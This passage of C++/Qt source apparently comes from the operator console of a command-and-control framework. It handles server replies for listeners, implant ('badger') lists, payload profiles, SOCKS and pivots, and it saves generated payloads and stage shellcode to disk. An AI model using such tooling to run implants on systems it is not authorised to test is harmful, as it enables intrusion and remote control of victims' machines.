            if (!lkeys.isEmpty()) {
                const QString lname = lkeys.first();
                const QJsonObject cfg = listener.value(lname).toObject();
                QJsonArray profiles = obj.value(QString::fromUtf8("profile_list")).toArray();
                if (cfg.contains(QString::fromUtf8("dnshost"))) {
                    EditDohListener *dlg = new EditDohListener(this);
                    dlg->setAttribute(Qt::WA_DeleteOnClose);
                    dlg->setProperty("_ws", property("_ws"));
                    dlg->setProperty("_listener_name", lname);
                    dlg->setProperty("_listener_config", cfg);
                    dlg->setProperty("_profile_list", profiles);
                    dlg->setProperty("_bind_ips", property("_bind_ips"));
                    dlg->show();
                } else {
                    EditHttpListener *dlg = new EditHttpListener(this);
                    dlg->setAttribute(Qt::WA_DeleteOnClose);
                    dlg->setProperty("_ws", property("_ws"));
                    dlg->setProperty("_listener_name", lname);
                    dlg->setProperty("_listener_config", cfg);
                    dlg->setProperty("_profile_list", profiles);
                    dlg->setProperty("_bind_ips", property("_bind_ips"));
                    dlg->show();
                }
            }
        }
        break;
    }
    case 29:
        if (status)
            info(QString::fromUtf8("Root page changed"));
        else
            error(QString::fromUtf8("Error loading page"));
        break;
    case 30:
        if (!status) {
            error(QString::fromUtf8("Error adding payload configuration"));
            break;
        }
        if (obj.value(QString::fromUtf8("show")).toBool(false) &&
            obj.contains(QString::fromUtf8("payload_config")))
            payloadParser(obj.value(QString::fromUtf8("payload_config")).toObject());
        break;
    case 31:
    case 32: {
        if (!status) {
            error(task == 31 ? QString::fromUtf8("Error loading payload configuration")
                             : QString::fromUtf8("Error deleting payload configuration"));
            break;
        }
        if (task == 31 && obj.value(QString::fromUtf8("edit")).toBool(false)) {
            QJsonObject config = obj;
            QJsonArray existing = config.value(QString::fromUtf8("profile_list")).toArray();
            config.remove(QString::fromUtf8("profile_list"));
            config.remove(QString::fromUtf8("access"));
            config.remove(QString::fromUtf8("edit"));
            config.remove(QString::fromUtf8("status"));
            config.remove(QString::fromUtf8("task"));
            AddPayloadProfile *dlg = new AddPayloadProfile(this);
            dlg->setAttribute(Qt::WA_DeleteOnClose);
            dlg->setProperty("_ws", property("_ws"));
            dlg->setProperty("_payload_config", config);
            dlg->setProperty("_existing_names", existing);
            dlg->show();
            break;
        }
        if (task == 31 && obj.contains(QString::fromUtf8("bgrlist"))) {
            SwitchProfile *dlg = new SwitchProfile(this);
            dlg->setAttribute(Qt::WA_DeleteOnClose);
            dlg->setProperty("_ws", property("_ws"));
            dlg->setProperty("_bgrlist", obj.value(QString::fromUtf8("bgrlist")));
            dlg->setProperty("_profiles", property("_profiles"));
            dlg->setLastSavedDirectory(ccLastDir(this));
            dlg->show();
            break;
        }
        if (obj.contains(QString::fromUtf8("payload_config"))) {
            const QJsonObject pc = obj.value(QString::fromUtf8("payload_config")).toObject();
            setProperty("_profiles", pc);
            setProperty("_payload_configs", pc);
            payloadParser(pc);
            break;
        }
        error(QString::fromUtf8("Error loading payload configuration"));
        break;
    }
    case 33:
        if (!status)
            error(QString::fromUtf8("Error adding autorun command"));
        break;
    case 34:
        if (!status)
            error(QString::fromUtf8("Error listing autoruns"));
        else if (obj.contains(QString::fromUtf8("autoruns")))
            autorunParser(obj.value(QString::fromUtf8("autoruns")).toArray());
        break;
    case 35:
        if (status) {
            if (obj.contains(QString::fromUtf8("autoruns")))
                autorunParser(obj.value(QString::fromUtf8("autoruns")).toArray());
        } else {
            error(QString::fromUtf8("Error deleting payload configuration"));
        }
        break;
    case 36:
        if (status) {
            if (obj.contains(QString::fromUtf8("payload_dat")) &&
                obj.contains(QString::fromUtf8("ptype")) &&
                obj.contains(QString::fromUtf8("save_path"))) {
                const QString path = obj.value(QString::fromUtf8("save_path")).toString();
                QFile file(path);
                if (!file.open(QIODevice::WriteOnly)) {
                    error(QString::fromUtf8("Unable to open file"));
                    break;
                }
                const QByteArray data = QByteArray::fromBase64(
                    obj.value(QString::fromUtf8("payload_dat")).toString().toUtf8());
                file.write(data);
                file.flush();
                file.close();
                const int ptype = obj.value(QString::fromUtf8("ptype")).toInt(0);
                QString msg;
                if (ptype == 4)
                    msg = QString::fromUtf8("Payload of ") + QString::number(data.size())
                          + QString::fromUtf8(" bytes (dll) saved to ");
                else if (ptype == 5 || ptype == 10)
                    msg = QString::fromUtf8("Payload of ") + QString::number(data.size())
                          + QString::fromUtf8(" bytes (svc) saved to ");
                else
                    msg = QString::fromUtf8("Payload of ") + QString::number(data.size())
                          + QString::fromUtf8(" bytes (raw) saved to ");
                ccShowCopyMessage(this, QString::fromUtf8("Saved"), msg, path);
            } else {
                error(QString::fromUtf8("Error downloading payload"));
            }
        }
        break;
    case 37:
        if (status) {
            if (obj.contains(QString::fromUtf8("user_activity"))) {
                UserActivity *dlg = new UserActivity(
                    obj.value(QString::fromUtf8("user_activity")).toObject(), this);
                dlg->setAttribute(Qt::WA_DeleteOnClose);
                dlg->setLastSavedDirectory(ccLastDir(this));
                dlg->show();
            } else {
                error(QString::fromUtf8("User has no activity"));
            }
        }
        break;
    case 39:
        if (status) {
            ui->textEdit_webactivity->clear();
            if (obj.contains(QString::fromUtf8("web")))
                ui->textEdit_webactivity->setText(obj.value(QString::fromUtf8("web")).toString());
            else if (obj.contains(QString::fromUtf8("deauth")))
                ui->textEdit_webactivity->setText(obj.value(QString::fromUtf8("deauth")).toString());
        }
        break;
    case 40:
        if (!status) {
            error(obj.value(QString::fromUtf8("error")).toString());
            break;
        }
        if (obj.contains(QString::fromUtf8("listener_name")) &&
            obj.contains(QString::fromUtf8("build"))) {
            if (obj.contains(QString::fromUtf8("payload_config"))) {
                Stager *dlg = new Stager(this);
                dlg->setAttribute(Qt::WA_DeleteOnClose);
                dlg->setProperty("_ws", property("_ws"));
                dlg->setProperty("_profiles", obj.value(QString::fromUtf8("payload_config")).toObject());
                dlg->setProperty("_listener_name",
                                 obj.value(QString::fromUtf8("listener_name")).toString());
                dlg->show();
            }
            if (obj.value(QString::fromUtf8("build")).toBool(false) &&
                obj.contains(QString::fromUtf8("stage")) &&
                obj.contains(QString::fromUtf8("save_path"))) {
                const QString path = obj.value(QString::fromUtf8("save_path")).toString();
                QFile file(path);
                if (!file.open(QIODevice::WriteOnly)) {
                    error(QString::fromUtf8("Unable to open file"));
                    break;
                }
                const QByteArray data = QByteArray::fromBase64(
                    obj.value(QString::fromUtf8("stage")).toString().toUtf8());
                file.write(data);
                file.flush();
                file.close();
                const QString msg = QString::fromUtf8("Stage shellcode of ")
                                    + QString::number(data.size())
                                    + QString::fromUtf8(" bytes saved to ");
                ccShowCopyMessage(this, QString::fromUtf8("Saved"), msg, path);
            } else {
                error(QString::fromUtf8("Error fetching stage information"));
            }
        } else {
            error(QString::fromUtf8("Error fetching stage information"));
        }
        break;
    case 41:
        if (status) {
            if (obj.contains(QString::fromUtf8("listener_name"))) {
                const QString lname = obj.value(QString::fromUtf8("listener_name")).toString();
                if (obj.contains(QString::fromUtf8("remove")))
                    info(QString::fromUtf8("Stage disabled: ") + lname);
                else
                    info(QString::fromUtf8("Stage added: ") + lname);
            } else {
                error(QString::fromUtf8("Error fetching stage information"));
            }
        } else {
            error(QString::fromUtf8("Error fetching stage information"));
        }
        break;
    case 43:
        if (status) {
            if (obj.contains(QString::fromUtf8("type")) &&
                obj.value(QString::fromUtf8("type")).toString() == QString::fromUtf8("get")) {
                if (obj.contains(QString::fromUtf8("badger_list"))) {
                    LoadClickScript *page = new LoadClickScript();
                    page->setAttribute(Qt::WA_DeleteOnClose);
                    page->setProperty("_ws", property("_ws"));
                    page->setProperty("_badgers", obj.value(QString::fromUtf8("badger_list")).toArray());
                    page->setProperty("_scripts", obj.value(QString::fromUtf8("click_script")).toObject());
                    const int idx = ui->tabWidget->addTab(page, QString::fromUtf8("Click Script"));
                    QTabBar *bar = ui->tabWidget->tabBar();
                    QPushButton *btn = new QPushButton(page);
                    btn->setIcon(QIcon(QString::fromUtf8(":/icons/close.png")));
                    btn->setFixedSize(20, 20);
                    bar->setTabButton(idx, QTabBar::RightSide, btn);
                    QSignalMapper *mapper = new QSignalMapper(this);
                    connect(btn, &QPushButton::clicked, mapper, [mapper]() { mapper->map(); });
                    mapper->setMapping(btn, page);
                    connect(mapper, SIGNAL(mapped(QWidget *)), this, SLOT(closeWidgetbyIndex(QWidget *)));
                    ui->tabWidget->setCurrentWidget(page);
                }
            } else if (obj.contains(QString::fromUtf8("click_script"))) {
                AddClickScript *dlg = new AddClickScript(this);
                dlg->setAttribute(Qt::WA_DeleteOnClose);
                dlg->setProperty("_ws", property("_ws"));
                dlg->setProperty("_scripts", obj.value(QString::fromUtf8("click_script")).toObject());
                dlg->show();
            }
        }
        break;
    case 45:
        if (status) {
            if (obj.contains(QString::fromUtf8("listener")))
                info(QString::fromUtf8("Webhook enabled for '")
                     + obj.value(QString::fromUtf8("listener")).toString() + QString::fromUtf8("'"));
            else
                info(QString::fromUtf8("Webhook disabled!"));
        } else {
            error(QString::fromUtf8("Error modifying webhook!"));
        }
        break;
    case 49:
        if (!status) {
            error(QString::fromUtf8("Error toggling DOH/DNS logs!"));
            break;
        }
        if (obj.contains(QString::fromUtf8("debug"))) {
            if (obj.value(QString::fromUtf8("debug")).toBool(false))
                info(QString::fromUtf8("DOH/DNS debug logs enabled. DOH/DNS logs will be added to Watchlist logs"));
            else
                info(QString::fromUtf8("DOH/DNS debug logs disabled"));
        }
        break;
    case 51:
        if (status && obj.contains(QString::fromUtf8("socks_info"))) {
            SocksManager *dlg = new SocksManager(this);
            dlg->setAttribute(Qt::WA_DeleteOnClose);
            dlg->setProperty("_ws", property("_ws"));
            dlg->setProperty("_socks", obj.value(QString::fromUtf8("socks_info")).toObject());
            dlg->show();
        } else {
            info(QString::fromUtf8("Socks server not started"));
        }
        break;
    case 56:
        if (status && obj.contains(QString::fromUtf8("tcp_pivots"))) {
            TcpPivotViewer *dlg = new TcpPivotViewer(this);
            dlg->setAttribute(Qt::WA_DeleteOnClose);
            dlg->setProperty("_pivots", obj.value(QString::fromUtf8("tcp_pivots")).toObject());
            dlg->show();
        } else {
            info(QString::fromUtf8("No TCP Listeners"));
        }
        break;
    case 59:
        if (status && obj.contains(QString::fromUtf8("bgr_list"))) {
            const QJsonArray arr = obj.value(QString::fromUtf8("bgr_list")).toArray();
            QTableWidget *table = ui->tableWidget_badger;
            QJsonObject badgers = property("_badgers").toJsonObject();
            QMap<QString, QTimer *> *timers = ccTimerMap(this);
            for (int i = 0; i < arr.size(); ++i) {
                const QString id = arr.at(i).toString();
                int row = -1;
                for (int r = 0; r < table->rowCount(); ++r) {
                    if (ccCell(table, r, 4) == id) {
                        row = r;
                        break;
                    }
                }
                table->blockSignals(true);
                ccRemoveBadgerTimers(this, timers, id);
                if (row >= 0)
                    table->removeRow(row);
                table->blockSignals(false);
                badgers.remove(id);
            }
            setProperty("_badgers", badgers);
        }
        break;
    case 60:
        if (status && obj.contains(QString::fromUtf8("rportfwd_info"))) {
            const QJsonObject data = obj.value(QString::fromUtf8("rportfwd_info")).toObject();
            if (!data.isEmpty()) {
                RportForwardManager *dlg = new RportForwardManager(data, this);
                dlg->setAttribute(Qt::WA_DeleteOnClose);
                dlg->show();
            } else {
                info(QString::fromUtf8("No reverse port forwards"));
            }
        } else {
            info(QString::fromUtf8("No reverse port forwards"));
        }
        break;
    case 61:
        if (!status) {
            error(QString::fromUtf8("Error loading payload configuration"));
            break;
        }
        if (!obj.contains(QString::fromUtf8("type")) ||
            !obj.contains(QString::fromUtf8("profile_list"))) {
            error(QString::fromUtf8("Error loading payload configuration"));
            break;
        }
        if (obj.value(QString::fromUtf8("type")).toString() == QString::fromUtf8("http")) {
            AddListener *dlg = new AddListener(this);
            dlg->setAttribute(Qt::WA_DeleteOnClose);
            dlg->setProperty("_ws", property("_ws"));
            dlg->setProperty("_bind_ips", property("_bind_ips"));
            dlg->setProperty("_existing_names", obj.value(QString::fromUtf8("profile_list")));
            dlg->setLastSavedDirectory(ccLastDir(this));
            dlg->show();
        } else if (obj.value(QString::fromUtf8("type")).toString() == QString::fromUtf8("doh")) {
            AddDOHListener *dlg = new AddDOHListener(this);
            dlg->setAttribute(Qt::WA_DeleteOnClose);
            dlg->setProperty("_ws", property("_ws"));
            dlg->setProperty("_existing_names", obj.value(QString::fromUtf8("profile_list")));
            dlg->setLastSavedDirectory(ccLastDir(this));
            dlg->show();
        }
        break;
    case 63:
        if (!status) {
            error(QString::fromUtf8("Error toggling user-agent ualidation!"));
            break;
        }
        if (obj.contains(QString::fromUtf8("enabled"))) {
            if (obj.value(QString::fromUtf8("enabled")).toBool(false))
                info(QString::fromUtf8("User-Agent validation for listeners enabled"));
            else
                info(QString::fromUtf8("User-Agent validation for listeners disabled"));
        }
        break;
    default:
        break;
    }
}

// __END__

